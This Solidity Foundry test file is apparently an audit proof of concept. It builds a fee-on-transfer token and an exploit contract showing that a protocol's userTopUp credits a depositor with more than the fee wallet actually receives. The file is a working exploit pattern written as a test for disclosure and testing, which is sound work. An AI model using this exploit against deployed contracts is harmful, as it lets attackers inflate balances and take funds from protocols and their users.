// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract FeeToken_9020_L11_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;
    address public feeWallet;
    uint256 public constant FEE_BPS = 1000;

    function setFeeWallet(address w) external { feeWallet = w; }
    function mint(address to, uint256 amt) external { balanceOf[to] += amt; totalSupply += amt; }
    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }
    function transfer(address to, uint256 amt) external returns (bool) {
        require(balanceOf[msg.sender] >= amt, "bal");
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        return true;
    }
    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        require(allowance[from][msg.sender] >= amt, "allow");
        allowance[from][msg.sender] -= amt;
        require(balanceOf[from] >= amt, "bal");
        balanceOf[from] -= amt;
        uint256 fee = amt * FEE_BPS / 10000;
        uint256 net = amt - fee;
        balanceOf[to] += net;
        balanceOf[feeWallet] += fee;
        return true;
    }
}

contract Exploit_9020_L11_r1 is ExhibitHarness {
    FeeToken_9020_L11_r1 internal feeToken;
    address internal attacker;
    address internal feeWallet;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        attacker = vm.addr(0xA11CE);
        feeWallet = blueprint.feeCollectionWalletAddress();
        _attacker(attacker);
        _protocol(address(blueprint));
        _protocol(feeWallet);

        feeToken = new FeeToken_9020_L11_r1();
        feeToken.setFeeWallet(feeWallet);
        _measureToken(address(feeToken));

        // admin adds the fee token as a payment address
        blueprint.addPaymentAddress(address(feeToken));

        // attacker mints, approves, and calls userTopUp
        vm.startPrank(attacker);
        feeToken.mint(attacker, 1000e18);
        feeToken.approve(address(blueprint), type(uint256).max);
        uint256 before = feeToken.balanceOf(feeWallet);
        blueprint.userTopUp(address(feeToken), 1000e18);
        vm.stopPrank();

        uint256 credit = blueprint.userTopUpMp(attacker, address(feeToken));
        uint256 delta = feeToken.balanceOf(feeWallet) - before;

        // harmful outcome: credit inflated beyond actual funds received
        assertGt(credit, delta, "credit not inflated");
    }
}
